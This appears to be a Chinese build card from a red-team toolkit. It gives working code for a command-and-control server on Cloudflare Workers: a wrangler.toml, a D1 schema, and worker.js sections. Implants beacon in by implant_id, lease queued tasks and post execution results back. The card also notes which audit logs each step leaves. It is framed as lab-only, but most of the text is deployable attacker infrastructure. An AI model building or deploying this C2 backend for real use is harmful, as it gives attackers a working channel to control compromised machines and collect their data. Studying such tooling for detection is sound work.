| 退出码 | 短码 | 触发场景（`selftest.mjs` 与校验命令） |
| --- | --- | --- |
| 0 | `E_OK` | `selftest.mjs --help`；`--selftest`（或默认模式）全部 D1、KV、401 零日志、限长与配置断言通过，stdout 末行输出 `self-check ok`；`node --input-type=module --check < worker.js` 与 `node --check selftest.mjs` 语法检查通过；`wrangler deploy --dry-run --outdir dist` 打包成功；`wrangler d1 migrations apply DB --local` 本地迁移成功 |
| 1 | `E_ARG` | 自检脚本未知参数、缺值、传了禁止的 `--channel-token`；`uri_prefix`/`implant_id`/`task_ttl`/`lease_sec`/`log_level`/`backend` 格式或范围越界；`channel_token` 长度或字符集不符；显式 `--config` 或 `CSKF_CONFIG` 指定的配置文件不存在、是目录或超 1 MiB；Wrangler CLI 参数或 `wrangler.toml` 配置语法错误（Wrangler 自身退出码通常为 1） |
| 2 | `E_NET` / `E_INTERNAL` | `selftest.mjs` 主流程未预期异常兜底（非 `CheckError`）；`wrangler dev`/`wrangler secret put`/`wrangler d1 migrations apply` 在需要连接 Cloudflare API 时遇到网络或鉴权失败（本地 `--local` 模式不依赖外网；D02 网络/服务类失败不返回 0） |
| 3 | `E_JSON` / `E_VERIFY` | 配置文件存在但 JSON 语法错误、含 UTF-8 BOM、非 UTF-8 或顶层不是对象（`E_JSON`）；JSON 字段类型不符（如 `task_ttl` 为对象/布尔值或非整数字符串，`E_VERIFY`）；自检中任何 `assert` 断言失败（`E_VERIFY`），例如 401 产生了 `console` 日志、D1 `batch` 失败后结果未回滚、KV 轮转顺序不符 |
| 4 | `E_PERM` | 配置文件存在但读取权限被拒（Node `EACCES`/`EPERM`）；本地 `.wrangler` 或 `dist` 目录写入权限被拒导致 Wrangler 失败（归类参考） |

构建：`node --input-type=module --check < worker.js && node --check selftest.mjs`（Node.js 20+；`worker.js` 含 `export default` 且无 `package.json` 声明 `"type":"module"`，故用 `--input-type=module` 从标准输入做 ESM 语法解析；`selftest.mjs` 扩展名天然为 ESM；两条检查均不生成编译产物，也不安装任何 npm 包）。

校验：`wrangler deploy --dry-run --outdir dist`（Wrangler 3.80+；在临时实验目录先把 `wrangler.toml` 中的 `<CLOUDFLARE_ACCOUNT_ID>`、`<KV_NAMESPACE_ID>`、`<D1_DATABASE_ID>`、`<URI_PREFIX>`、`<TASK_TTL>`、`<LEASE_SEC>` 替换为测试值，只打包校验 `worker.js` 与配置、不发布 Worker，校验后删除 `dist/`）；离线自检执行 `node selftest.mjs`（Node.js 20+，只读同目录 `worker.js`、内存模拟 KV/D1、不联网不监听端口，期望 stdout 末行 `self-check ok`、退出码 0）；本地服务端到端联调先执行 `wrangler d1 migrations apply DB --local` 建本地表，再在不提交的 `.dev.vars` 写入本地测试 `CHANNEL_TOKEN` 后运行 `wrangler dev --local --port 8787`，用 `curl` 向 `http://127.0.0.1:8787/api/v1` 发送 `POST` 验证 401/200/204，测试后清空本地数据并删除 `.dev.vars`、`.wrangler/` 与 `dist/`（详细步骤见「清理与回滚」与下文说明）。

## 代码单元

源码与配置按职责分为 13 段：`wrangler.toml` 1 段、`migrations/0001_init.sql` 1 段、`worker.js` 5 段、`selftest.mjs` 6 段。同一文件的各段按标注的文件名与段序拼合（去掉每块首行「第 n/N 段」标注注释即可，保留注释也不影响编译或运行）即得对应完整文件；所有段边界都落在函数、类或完整配置节边界，单个函数不跨块。块首标注中的 `第 n/N 段` 以各自文件内编号为准（如 `worker.js 第 1/5 段`、`selftest.mjs 第 1/6 段`）。下方每小节依次给出 1–3 句职责解析、一个代码块与紧邻的 `条件：`、`检测/噪声：` 两行。

### 1. Wrangler 配置模板：KV `TASKS` 与 D1 `DB` 最小绑定

本段给出完整的 `wrangler.toml` 模板：顶层写入账号占位符、Worker 名称、`main`、兼容日期与仅自有测试域的路由（示例域用保留域 `lab.test`，部署前换成自有测试域；若只用 `workers.dev` 子域测试，也可删 `routes` 并设 `workers_dev = true`），显式关闭 `preview_urls` 减少公开入口。`[[kv_namespaces]]` 只绑定 `TASKS`，`[[d1_databases]]` 只绑定 `DB` 并指定 `migrations_dir = "migrations"`；`[vars]` 只放非敏感的 `URI_PREFIX`、`BACKEND`、`LEASE_SEC`、`TASK_TTL`，绝不写 `CHANNEL_TOKEN`。

```toml
# wrangler.toml 第 1/1 段：Worker 元数据、TASKS KV 与 DB D1 最小绑定
# 仅用于自有 Cloudflare 测试账号与隔离靶场；部署或 --dry-run 前替换尖括号占位符。
# 本文件禁止出现 CHANNEL_TOKEN：它由 wrangler secret put CHANNEL_TOKEN 写入。

# Worker 名称：自检脚本与清理命令均引用此名，避免与账号下其他 Worker 混淆。
name = "cskf-lab-worker-kv-d1"

# 入口模块：同目录 worker.js，导出 default.fetch(req, env)。
main = "worker.js"

# 账号 ID 占位符：32 位十六进制；仅用于 wrangler 定位目标账号，不暴露给 Worker 代码。
account_id = "<CLOUDFLARE_ACCOUNT_ID>"

# 兼容日期：固定 Workers 运行时行为基线；升级 Wrangler 后可按官方说明调整并重新校验。
compatibility_date = "2024-09-23"

# 不启用 workers.dev 默认子域与预览 URL，减少路由之外的公开入口。
# 若实验只用 workers.dev 测试子域而不绑定自有域，可改 workers_dev = true 并删除 routes。
workers_dev = false
preview_urls = false

# 测试路由：lab.test 是保留示例域，必须替换为自有测试域名（zone_name 同步替换）。
# 路由只在 Cloudflare 边缘决定哪些 Host/路径进入本 Worker，Worker 内还会再校验精确路径。
routes = [
  { pattern = "lab.test/*", zone_name = "lab.test" }
]

# Workers KV 绑定：Worker 内通过 env.TASKS 访问，只绑这一个命名空间。
[[kv_namespaces]]
binding = "TASKS"

# KV 命名空间 ID：32 位十六进制占位符，用 wrangler kv namespace list 查自有测试命名空间。
id = "<KV_NAMESPACE_ID>"

# 本地 wrangler dev --local 使用本地模拟 KV，不连远端命名空间；
# 如需单独指定本地预览命名空间 ID，可在此补 preview_id（同为测试命名空间）。

# D1 数据库绑定：Worker 内通过 env.DB 访问，只绑这一个数据库。
[[d1_databases]]
binding = "DB"

# 数据库名称与 ID：database_id 为 UUID 格式占位符，必须与 database_name 同属测试数据库。
database_name = "cskf-lab-worker-kv-d1"
database_id = "<D1_DATABASE_ID>"

# 迁移目录：migrations/0001_init.sql 由 wrangler d1 migrations apply 读取。
migrations_dir = "migrations"

# 非敏感变量：[vars] 的值在配置文件和部署元数据中以明文存在，只放非机密参数。
[vars]
# 唯一允许的精确请求路径（POST <URI_PREFIX>），替换尖括号占位符为如 /api/v1 的值。
URI_PREFIX = "<URI_PREFIX>"

# 存储分支选择："d1" 走 D1 原子租约与事务批提交；"kv" 走 KV 轮转队列。
BACKEND = "d1"

# D1 租约秒数（[vars] 中写成字符串，Worker 用 Number 解析并校验 1..3600 整数）。
LEASE_SEC = "<LEASE_SEC>"

# KV 结果键 expirationTtl 秒数（必须 >=60 整数，上限取 2592000=30 天）。
TASK_TTL = "<TASK_TTL>"

# secret 不在本文件定义，部署到测试环境后执行（在含本文件的目录运行）：
#   wrangler secret put CHANNEL_TOKEN
# 值要求 16..256 字符且仅含 [A-Za-z0-9._~-]（建议 openssl rand -hex 32 生成）。
# 本地 wrangler dev --local 从同目录 .dev.vars 读取 CHANNEL_TOKEN=...（该文件不提交）。
# 清理时删除 secret：wrangler secret delete CHANNEL_TOKEN，或直接删除测试 Worker。
```
条件：见卡头前提；需先创建测试 KV 命名空间与测试 D1 数据库并替换所有尖括号占位符，`URI_PREFIX` 填 `/api/v1` 一类值（不要再带尖括号），`TASK_TTL` 填 60–2592000 整数、`LEASE_SEC` 填 1–3600 整数；`lab.test` 必须替换为自有测试域。
检测/噪声：修改 `wrangler.toml` 并在自有账号执行 `deploy`/`secret put`/`routes` 变更会写入 Cloudflare 账户审计日志（Audit Logs）的 Worker、路由、secret 与绑定变更事件；`--dry-run` 只在本地生成 `dist/` 不触发远端变更。模板本身不产生请求流量。

### 2. D1 迁移 SQL：`tasks`、`results` 表与覆盖索引

本段是完整的 `migrations/0001_init.sql`：`tasks` 以 16 位十六进制任务 ID 为主键，含 `implant_id`、`payload`、`status`（限定 `pending`/`leased`/`done`）、`lease_until` 与 `created_at`；复合索引 `idx_tasks_claim(implant_id, status, created_at)` 正好覆盖租约子查询的过滤与排序列，避免全表扫描和临时排序；`results` 以 `task_id` 为主键支撑幂等 `ON CONFLICT` 写入。文件内不写 `BEGIN`/`COMMIT`（Wrangler D1 迁移器按迁移文件管理事务并记录 `d1_migrations` 表）。

```sql
-- migrations/0001_init.sql 第 1/1 段：D1 tasks/results 表与查询索引
-- 用于 Cloudflare D1（SQLite 方言），由 wrangler d1 migrations apply DB --local（或测试库）执行。
-- 前提：先执行本迁移建表，再启动 Worker 处理请求；测试后清空数据或删除测试库。
-- 时间字段约定：created_at 与 lease_until 均为 Unix epoch 毫秒 INTEGER（UTC，不受时区影响）。

-- 任务表：保存待下发任务、所属客户端标识与租约状态。
CREATE TABLE tasks (
  -- id：任务唯一标识，16 位小写十六进制字符串，与客户端 result.task_id 对齐。
  id TEXT PRIMARY KEY,

  -- implant_id：目标客户端标识，约束字符集与 Worker 正则一致（1..64 字符的非空文本，
  -- 本卡 Worker 只发 8..64 字符的合法值；SQL 层不硬编码正则以免与参数绑定混淆）。
  implant_id TEXT NOT NULL,

  -- payload：下发给客户端的不透明任务文本（如教学 echo 字符串），Worker 原样放进 JSON 返回。
  -- 表内不存令牌与凭据；测试数据仅放合成文本。
  payload TEXT NOT NULL,

  -- status：任务状态机。pending=待领取；leased=已被某次原子 UPDATE 租出；done=结果已回传。
  status TEXT NOT NULL DEFAULT 'pending'
    CHECK (status IN ('pending', 'leased', 'done')),

  -- lease_until：租约到期毫秒时间戳；pending/done 时允许为 NULL，leased 时由 Worker 写入。
  lease_until INTEGER,

  -- created_at：任务创建毫秒时间戳；租约子查询按它升序取最早一条，保证先进先出顺序。
  created_at INTEGER NOT NULL
);

-- 领取覆盖索引：列顺序 (implant_id, status, created_at) 对应
-- WHERE implant_id=? AND status='pending' ORDER BY created_at LIMIT 1，
-- 使子查询直接沿索引顺序定位首个满足项，无需额外排序临时表。
CREATE INDEX idx_tasks_claim ON tasks (implant_id, status, created_at);

-- 租约巡检索引：供操作者排查 lease_until 已到期的 leased 行（按 status 与 lease_until 过滤），
-- 也可用于清理脚本统计当前未完成租约数量。
CREATE INDEX idx_tasks_status_lease ON tasks (status, lease_until);

-- 结果表：保存客户端回传的 result 对象（序列化为 JSON 文本存于 payload 列）。
CREATE TABLE results (
  -- task_id：对应被回报任务的 id，作为主键；重复回传用 ON CONFLICT 覆盖实现幂等。
  task_id TEXT PRIMARY KEY,

  -- implant_id：回报该结果的客户端标识；用于按客户端审计哪些节点回报了哪些任务。
  implant_id TEXT NOT NULL,

  -- payload：result JSON 对象的紧凑序列化文本（含 task_id、output、可选 rc），不是明文日志。
  payload TEXT NOT NULL,

  -- created_at：Worker 写入该结果时的毫秒时间戳（同一 task_id 覆盖时更新为最新回传时间）。
  created_at INTEGER NOT NULL
);

-- 结果查询索引：支撑操作者按 implant_id 查询某客户端的结果并按时间排序审计。
CREATE INDEX idx_results_implant_time ON results (implant_id, created_at);

-- 说明：Wrangler 会在数据库内自动维护 d1_migrations 表记录已应用的 0001_init.sql；
-- 本文件不含 BEGIN/COMMIT，避免嵌套事务导致迁移器报错。
-- 注意：本迁移只建结构、不插入任何预置任务；测试任务由操作者显式 INSERT 注入。
```
条件：见卡头前提；需已创建测试 D1 数据库并在 `wrangler.toml` 正确配置 `binding = "DB"` 与 `migrations_dir`；本地执行 `wrangler d1 migrations apply DB --local` 只写入当前目录 `.wrangler/state` 下的本地 SQLite 文件，加 `--remote` 才会写远端测试库。
检测/噪声：远端 `migrations apply --remote` 与后续任务 `INSERT` 属于 D1 控制面与数据面写操作，会产生 D1 查询计数与写入行指标；本地 `--local` 只产生宿主机 `.wrangler/` 下的文件读写，不产生 Cloudflare 网络请求。

### 3. `worker.js`：常量、错误响应与 `validateEnv` 绑定校验

本段是 `worker.js` 的第 1/5 段，给出文件头注释、正则与容量常量、统一 JSON/空体响应构造器以及 `validateEnv(env)`。`validateEnv` 在每次请求开头同步运行，核对 `URI_PREFIX`、`BACKEND`、`LEASE_SEC`、`TASK_TTL`、`CHANNEL_TOKEN` 与所选后端的绑定对象是否存在且接口齐全；任何一项不合规返回 `null`，由 `fetch` 走失败闭锁 503，绝不带错运行。响应构造函数集中设置 `Cache-Control: no-store`，保证全端点不被缓存。

```js
// worker.js 第 1/5 段：常量、响应构造与 validateEnv 绑定校验
// Cloudflare Worker + KV/D1 轮询端点（R-C2X-123）——仅用于自有测试域与隔离靶场。
// 入口：wrangler.toml 的 main 指向本文件；导出 default.fetch(req, env)。
// 依赖：Workers 运行时 Web Fetch/URL/Response/Headers/TextEncoder/TextDecoder 与 crypto.subtle；
//       存储经 env.DB（D1）或 env.TASKS（KV）访问；不使用 Node 内置模块、不发外部 fetch。
// 安全约束：env.CHANNEL_TOKEN 来自 wrangler secret；所有响应 no-store；401 不写任何日志。

// 64 KiB 请求体硬上限：与清单一致，超过即返回 413 E_FRAME，不进入 JSON 解析。
const MAX_BODY_BYTES = 65536;

// implant_id 正则：8..64 字符，首字符为字母或数字，其余允许字母/数字/下划线/连字符。
// 禁止冒号、点号、斜杠与空白，防止污染 KV 键前缀分隔和审计日志。
const IMPLANT_ID_RE = /^[A-Za-z0-9][A-Za-z0-9_-]{7,63}$/;

// result.task_id 与任务 id 的格式：16 位小写十六进制，对齐 D02 任务标识口径。
const TASK_ID_RE = /^[0-9a-f]{16}$/;

// secret 格式：与 D02 令牌字符集一致（16..256 位），仅检查形态，不打印值。
const SECRET_RE = /^[A-Za-z0-9._~-]{16,256}$/;

// URI_PREFIX 字符集：以单个 / 开头，仅 URI 安全字符；另在函数中拒绝连续 //。
const URI_PREFIX_RE = /^\/[A-Za-z0-9._~/-]+$/;

// TextEncoder 复用实例：编码 JSON/令牌文本为 UTF-8 字节供 crypto.subtle 使用。
const UTF8 = new TextEncoder();

// parseIntVar：把 [vars] 字符串或自检传入值解析为十进制整数；非整数字符串、NaN、越界均返回 null。
// 不用 parseInt("60abc") 这类会截断尾部的函数，避免把非法配置当成合法值。
function parseIntVar(value, min, max) {
  // 只接受字符串或数字，拒绝布尔值、对象与 null。
  if (typeof value !== "string" && typeof value !== "number") return null;
  // 字符串必须整体是纯十进制数字（允许前导负号后由范围拦截），排除空白、小数与单位后缀。
  const text = String(value).trim();
  if (!/^-?\d+$/.test(text)) return null;
  // 转成 Number 后做安全整数与闭区间上下界校验。
  const n = Number(text);
  if (!Number.isSafeInteger(n) || n < min || n > max) return null;
  return n;
}

// isValidPrefix：核对 URI_PREFIX 以单个 / 开头、无连续 //、长度 1..256；合法返回 true。
function isValidPrefix(prefix) {
  // 先做长度与正则检查，再排除 // 和危险后缀，保证精确路径比较的口径稳定。
  if (typeof prefix !== "string" || prefix.length < 1 || prefix.length > 256) return false;
  if (!URI_PREFIX_RE.test(prefix) || prefix.includes("//")) return false;
  return true;
}

// jsonObjResponse：序列化任意可 JSON 化对象为 Response，强制 no-store 防边缘或客户端缓存。
function jsonObjResponse(status, obj, extraHeaders = {}) {
  // 每次新建 headers 对象，避免不同请求之间共享可变 Headers 状态。
  const headers = {
    "Content-Type": "application/json; charset=utf-8",
    "Cache-Control": "no-store",
    ...extraHeaders,
  };
  // JSON.stringify 失败时由调用方外层兜底；正常分支只传纯对象。
  return new Response(JSON.stringify(obj), { status, headers });
}

// jsonError：按 D02 第 5.2 节三字段子集返回 {rc, err, data}；503 附带 Retry-After: 5 提示退避。
// data 只传固定英文短句，绝不包含令牌、SQL 绑定值、载荷正文或异常堆栈。
function jsonError(status, shortCode, rc, data) {
  // 503 服务暂不可用增加 Retry-After: 5，提示客户端 5 秒后再试而不是立即猛刷。
  const extra = status === 503 ? { "Retry-After": "5" } : {};
  return jsonObjResponse(status, { rc, err: shortCode, data }, extra);
}

// emptyNoStoreResponse：构造 0 字节响应（用于 204 与统一空体分支），只带 no-store。
function emptyNoStoreResponse(status) {
  // body 传 null 保证字节数为 0；204 不设 Content-Type 符合 HTTP 语义。
  return new Response(null, { status, headers: { "Cache-Control": "no-store" } });
}

// unauthorizedResponse：401 固定空体 + no-store + WWW-Authenticate；本函数绝不写日志。
// 所有鉴权失败路径都返回同一个外观，外部无法从响应区分是缺头还是令牌错误。
function unauthorizedResponse() {
  return new Response(null, {
    status: 401,
    headers: { "Cache-Control": "no-store", "WWW-Authenticate": "Bearer" },
  });
}

// validateEnv：校验 Worker 全部绑定与非敏感变量，成功返回规范化内部配置对象，失败返回 null。
// 输入 env 来自 Workers 运行时（或自检 mock）；返回 { uriPrefix, backend, leaseSec, taskTtl } 或 null。
function validateEnv(env) {
  // env 本身或 URI_PREFIX 不合法时直接失败闭锁，不继续读取任何存储。
  if (!env || typeof env !== "object" || !isValidPrefix(env.URI_PREFIX)) return null;
  // BACKEND 未显式给出时默认 d1；只接受 d1 或 kv 两个精确小写枚举值。
  const backend = env.BACKEND === undefined ? "d1" : env.BACKEND;
  if (backend !== "d1" && backend !== "kv") return null;
  // LEASE_SEC 限制 1..3600 秒，TASK_TTL 限制 60..2592000 秒（KV expirationTtl 最小 60 秒）。
  const leaseSec = parseIntVar(env.LEASE_SEC, 1, 3600);
  const taskTtl = parseIntVar(env.TASK_TTL, 60, 2592000);
  if (leaseSec === null || taskTtl === null) return null;
  // CHANNEL_TOKEN 必须是合法 secret；为空或含非法字符时拒绝服务，避免空令牌比对通过。
  if (typeof env.CHANNEL_TOKEN !== "string" || !SECRET_RE.test(env.CHANNEL_TOKEN)) return null;
  // 按所选分支核对 KV/D1 绑定句柄的必要方法，防止把缺绑定当成 204 静默返回。
  if (backend === "d1") {
    const dbOk = env.DB && typeof env.DB.prepare === "function" &&
      typeof env.DB.batch === "function";
    if (!dbOk) return null;
  } else {
    const kvOk = env.TASKS && typeof env.TASKS.get === "function" &&
      typeof env.TASKS.put === "function";
    if (!kvOk) return null;
  }
  // 校验全部通过后返回纯数据配置对象，后续函数不再直接读未校验的 env 字符串字段。
  return { uriPrefix: env.URI_PREFIX, backend, leaseSec, taskTtl };
}
```
条件：见卡头前提；`env` 由 Workers 运行时或自检脚本注入，`CHANNEL_TOKEN` 在 `wrangler.toml` 中不得出现，运行环境须支持全局 `TextEncoder` 与 `Response`（Node.js 20+ 自检同样具备）。
检测/噪声：本段只有纯内存计算与 `Response` 对象构造；`validateEnv` 失败本身不产生存储访问，由调用方记一条不含任何配置值的 `worker.config_invalid` ERROR 日志并回 503。所有响应构造函数固定输出 `Cache-Control: no-store`，在边缘 HTTP 日志中对应响应头特征（非任务内容特征）。

### 4. `worker.js`：摘要常量时间比较、限长读体与载荷校验

本段是 `worker.js` 的第 2/5 段，实现鉴权与请求体验证的全部原语：`sha256Bytes` 调 `crypto.subtle.digest`，`constantTimeEqual32` 用 XOR 累积做固定 32 次比较，`parseMediaType` 解析媒体类型，`readBodyLimited` 用流式 reader 强制 64 KiB 字节上限并严格 UTF-8 解码，`parseBeaconBody` 校验 `{implant_id, result?}` 并返回规范化后的白名单字段副本。所有失败路径只返回短码与固定英文说明，不泄漏原始输入。

```js
// worker.js 第 2/5 段：SHA-256 常量时间比较、限长读体与载荷校验
// sha256Bytes：计算字符串的 SHA-256 并返回 32 字节 Uint8Array；输入字符串，返回字节数组 Promise。
// 失败分支：crypto.subtle 不可用或 digest 抛错时向调用方 reject（由 fetch 外层按 503 兜底）。
async function sha256Bytes(text) {
  // TextEncoder 把令牌转为 UTF-8 字节，crypto.subtle.digest 接收 BufferSource。
  const data = UTF8.encode(text);
  const digest = await crypto.subtle.digest("SHA-256", data);
  // ArrayBuffer 转为固定 32 字节的 Uint8Array，便于逐字节 XOR 比较。
  return new Uint8Array(digest);
}

// constantTimeEqual32：比较两个 32 字节摘要；返回 true 表示完全相等，false 表示不等或长度异常。
// 循环固定 32 次且不用 === 字符串提前退出；V8 JIT 层面属尽力而为常量时间（见易错点第 5 条）。
function constantTimeEqual32(a, b) {
  // 防御非 32 字节输入：长度检查合并返回，不进入循环索引越界。
  if (!(a instanceof Uint8Array) || !(b instanceof Uint8Array)) return false;
  if (a.length !== 32 || b.length !== 32) return false;
  // diff 累积所有字节的差异位；任何一位不同都会使 diff 非零，且不因位置提前 break。
  let diff = 0;
  for (let i = 0; i < 32; i++) {
    diff |= a[i] ^ b[i];
  }
  return diff === 0;
}

// parseMediaType：从 Content-Type 提取小写媒体类型主值；输入头字符串，缺失返回空串。
// 例："application/json; charset=utf-8" -> "application/json"。
function parseMediaType(headerValue) {
  // 缺失头或非字符串统一当空串处理，调用方据此拒绝非 JSON 媒体类型。
  if (typeof headerValue !== "string") return "";
  // 按分号切掉 charset 等参数，去首尾空白并转小写（媒体类型大小写不敏感）。
  const semi = headerValue.indexOf(";");
  const main = semi >= 0 ? headerValue.slice(0, semi) : headerValue;
  return main.trim().toLowerCase();
}

// readBodyLimited：流式读取请求体并强制字节上限；输入 req 与 maxBytes（65536）。
// 成功返回 { ok:true, text, size }；超上限返回 { ok:false, size }；非法 UTF-8 抛 TypeError 由上层捕获。
async function readBodyLimited(req, maxBytes) {
  // 无 body 流时直接返回空文本，后续由 parseBeaconBody 按空请求体归 E_JSON。
  if (!req.body) return { ok: true, text: "", size: 0 };
  // 取得 ReadableStream 默认 reader，逐块按 Uint8Array.byteLength 累计真实字节数。
  const reader = req.body.getReader();
  const chunks = [];
  let total = 0;
  try {
    for (;;) {
      const { done, value } = await reader.read();
      if (done) break;
      total += value.byteLength;
      // 超过 65536 字节立即取消流并返回超限，已缓存分块上限约 64 KiB 加一个分块大小。
      if (total > maxBytes) {
        await reader.cancel().catch(() => {});
        return { ok: false, size: total };
      }
      chunks.push(value);
    }
  } finally {
    // 无论读完、取消或读取异常都释放 reader 锁，避免流锁泄漏影响运行时回收。
    reader.releaseLock();
  }
  // 合并所有分块到精确长度的 Uint8Array，避免先拼字符串造成二次内存膨胀。
  const merged = new Uint8Array(total);
  let offset = 0;
  for (const chunk of chunks) {
    merged.set(chunk, offset);
    offset += chunk.byteLength;
  }
  // fatal:true 拒绝孤立代理项与非法 UTF-8 字节序列，抛出的异常由 fetch 归为 400 E_JSON。
  const text = new TextDecoder("utf-8", { fatal: true }).decode(merged);
  return { ok: true, text, size: total };
}

// isPlainObject：判断值是否为非 null、非数组的对象，排除 Date/类实例等怪异输入在 JSON 下的表现。
function isPlainObject(v) {
  return v !== null && typeof v === "object" && !Array.isArray(v);
}

// parseBeaconBody：校验解码后的请求文本；成功返回 { ok:true, value }，失败返回带 shortCode/rc/msg/detail 的对象。
// 只做内存 JSON 解析与字段正则检查，不访问 KV/D1，不回显非法字段原值，防日志注入。
function parseBeaconBody(text) {
  // D02 E_JSON 明确拒绝 HTTP 空请求体与 UTF-8 BOM；0xFEFF 即 BOM 解码后的码元。
  if (text.length === 0 || text.charCodeAt(0) === 0xFEFF) {
    return { ok: false, shortCode: "E_JSON", rc: 3, msg: "empty body or BOM", detail: "empty body or BOM not allowed" };
  }
  let obj;
  try {
    // JSON.parse 解析失败抛 SyntaxError；原生行为对重复键取最后一个值。
    obj = JSON.parse(text);
  } catch {
    // 语法错误不附带解析器原始报错文本（其中可能含输入片段），固定归 E_JSON。
    return { ok: false, shortCode: "E_JSON", rc: 3, msg: "invalid json syntax", detail: "invalid JSON" };
  }
  // 顶层必须是普通对象：数组、null、字符串与数字一律按 D02 归 E_JSON（HTTP 400）。
  if (!isPlainObject(obj)) {
    return { ok: false, shortCode: "E_JSON", rc: 3, msg: "top-level json not object", detail: "top-level must be object" };
  }
  // implant_id 必填且匹配 IMPLANT_ID_RE；错误 msg 用固定文案，不拼接非法输入原串。
  if (typeof obj.implant_id !== "string" || !IMPLANT_ID_RE.test(obj.implant_id)) {
    return { ok: false, shortCode: "E_ARG", rc: 1, msg: "implant_id format rejected", detail: "implant_id format invalid" };
  }
  // 构造只含白名单字段的规范化对象，顶层多余键忽略不转发。
  const value = { implant_id: obj.implant_id };
  if (obj.result !== undefined) {
    // result 若存在必须是对象；task_id 为 16 位小写十六进制，output 为字符串。
    const r = obj.result;
    const rcOk = r && typeof r === "object" &&
      (r.rc === undefined || (Number.isInteger(r.rc) && r.rc >= 0 && r.rc <= 4));
    if (!isPlainObject(r) || typeof r.task_id !== "string" ||
        !TASK_ID_RE.test(r.task_id) || typeof r.output !== "string" || !rcOk) {
      return { ok: false, shortCode: "E_ARG", rc: 1, msg: "result schema rejected", detail: "result schema invalid" };
    }
    // 只复制 task_id/output 与可选 rc，丢弃 result 内部其他无关字段，避免写入库中夹带噪声。
    value.result = { task_id: r.task_id, output: r.output };
    if (r.rc !== undefined) value.result.rc = r.rc;
  }
  return { ok: true, value };
}
```
条件：见卡头前提；`sha256Bytes` 依赖 Workers 或 Node.js 20+ 的全局 `crypto.subtle`（非安全上下文下 Web Crypto 可能不可用，但 Workers 生产与本地 `wrangler dev` 默认提供 `crypto.subtle`）；`readBodyLimited` 需要 `req.body` 实现 Web `ReadableStream`（Workers 与 Node 20 `Request` 均满足）。
检测/噪声：本段纯计算不产生 KV/D1 子请求；摘要在内存中比较，日志与响应均不含令牌或摘要。流式超限取消（`reader.cancel()`）会在平台边缘日志中体现为 413 状态，若客户端同时仍在快速上传大请求体，连接可能被提前关闭（`ClientRequestBytes` 小于客户端发送总量）。

### 5. `worker.js`：D1 分支——结果先写、原子租约与 `env.DB.batch`

本段是 `worker.js` 的第 3/5 段，定义三条 SQL 常量并实现 `handleD1`：有 `result` 时把 `INSERT ... ON CONFLICT` 结果写入与 `UPDATE ... status='done'` 放在批前部，末尾统一追加清单给定的 `UPDATE ... RETURNING id,payload` 原子租约语句，整组通过一次 `env.DB.batch` 在同一事务内提交；无任务返回 204 所需的空结果标记，D1 异常直接抛给上层统一处理。

```js
// worker.js 第 3/5 段：D1 分支结果先写、原子租约与 env.DB.batch 事务
// LEASE_SQL：原子领取一条 pending 任务；相邻字符串拼接后字面与清单给定 SQL 完全一致。
// 子查询按 created_at 升序选该 implant_id 最早 pending 行，外层 UPDATE 与 RETURNING 在同一句内完成。
const LEASE_SQL =
  "UPDATE tasks SET status='leased', lease_until=? " +
  "WHERE id=(SELECT id FROM tasks WHERE implant_id=? AND status='pending' ORDER BY created_at LIMIT 1) " +
  "RETURNING id,payload";

// INSERT_RESULT_SQL：写入结果 JSON；task_id 主键冲突时覆盖 implant_id/payload/created_at。
// 幂等说明：客户端未收到 200 重发同一 result 不会插入重复行；payload 列为紧凑 JSON 文本。
const INSERT_RESULT_SQL =
  "INSERT INTO results (task_id, implant_id, payload, created_at) VALUES (?, ?, ?, ?) " +
  "ON CONFLICT(task_id) DO UPDATE SET implant_id=excluded.implant_id, " +
  "payload=excluded.payload, created_at=excluded.created_at";

// MARK_DONE_SQL：把对应已租出任务标记 done 并清空 lease_until。
// 限定 status='leased'：若结果迟到且任务已被重置/重新处于 pending 或他人租约外状态，不误改新状态。
const MARK_DONE_SQL =
  "UPDATE tasks SET status='done', lease_until=NULL " +
  "WHERE id=? AND implant_id=? AND status='leased'";

// handleD1：执行 D1 分支；输入 env、cfg（leaseSec）与 msg（implant_id、可选 result）。
// 返回 { status, obj, taskId, resultStored, kvOps }；D1 调用失败抛异常交由 fetch 归 503。
async function handleD1(env, cfg, msg) {
  // 统一取当前毫秒时间，租约截止时刻 = 当前毫秒 + leaseSec 秒 * 1000（整数毫秒绑定到 ?）。
  const now = Date.now();
  const leaseUntil = now + cfg.leaseSec * 1000;
  const stmts = [];
  let resultStored = false;

  if (msg.result !== undefined) {
    // 第 1 条（有结果先写 results）：结果落库排在整个批的首位，持久化后再完成后续状态流转。
    stmts.push(env.DB.prepare(INSERT_RESULT_SQL).bind(
      msg.result.task_id,
      msg.implant_id,
      JSON.stringify(msg.result),
      now,
    ));
    // 第 2 条：同步把被回报的 leased 任务状态改为 done，结果与任务状态在同一批内提交。
    stmts.push(env.DB.prepare(MARK_DONE_SQL).bind(
      msg.result.task_id,
      msg.implant_id,
    ));
    resultStored = true;
  }

  // 最后一条（或唯一一条）：原子租约语句；env.DB.prepare().bind() 只构造参数化语句，不在此刻发查询。
  stmts.push(env.DB.prepare(LEASE_SQL).bind(leaseUntil, msg.implant_id));

  // env.DB.batch 把整组语句作为一个事务提交：结果 INSERT、状态 UPDATE 与租约 UPDATE 同成同败。
  // 参数全部用 ? 占位绑定，客户端的 implant_id/task_id/output 不会被拼进 SQL 字符串。
  const batchOut = await env.DB.batch(stmts);

  // batch 返回值与 stmts 一一对应；租约语句始终在最后一位，从其 results 数组取 RETURNING 行。
  const last = batchOut[batchOut.length - 1];
  const rows = last && Array.isArray(last.results) ? last.results : [];
  if (rows.length === 0) {
    // 子查询未命中 pending 行时 UPDATE 影响 0 行、RETURNING 为空：返回 204 标记（无任务）。
    // 若本请求已提交 result，结果仍在同一批中成功落库，只是没有下一项任务可下发。
    return {
      status: 204,
      obj: null,
      taskId: msg.result ? msg.result.task_id : "",
      resultStored,
      kvOps: 0,
    };
  }

  // 取首个返回行：D1 行的 id 与 payload 字段名与 RETURNING id,payload 一一对应。
  const row = rows[0];
  return {
    status: 200,
    obj: { id: row.id, payload: row.payload },
    taskId: typeof row.id === "string" ? row.id : "",
    resultStored,
    kvOps: 0,
  };
}
```
条件：见卡头前提；`wrangler.toml` 已配置 `BACKEND = "d1"` 与 `[[d1_databases]]` 绑定 `DB`，且目标 D1 数据库已执行 `migrations/0001_init.sql` 建 `tasks`、`results` 表（表不存在时 `env.DB.batch` 抛错并整批回滚，返回 503）。
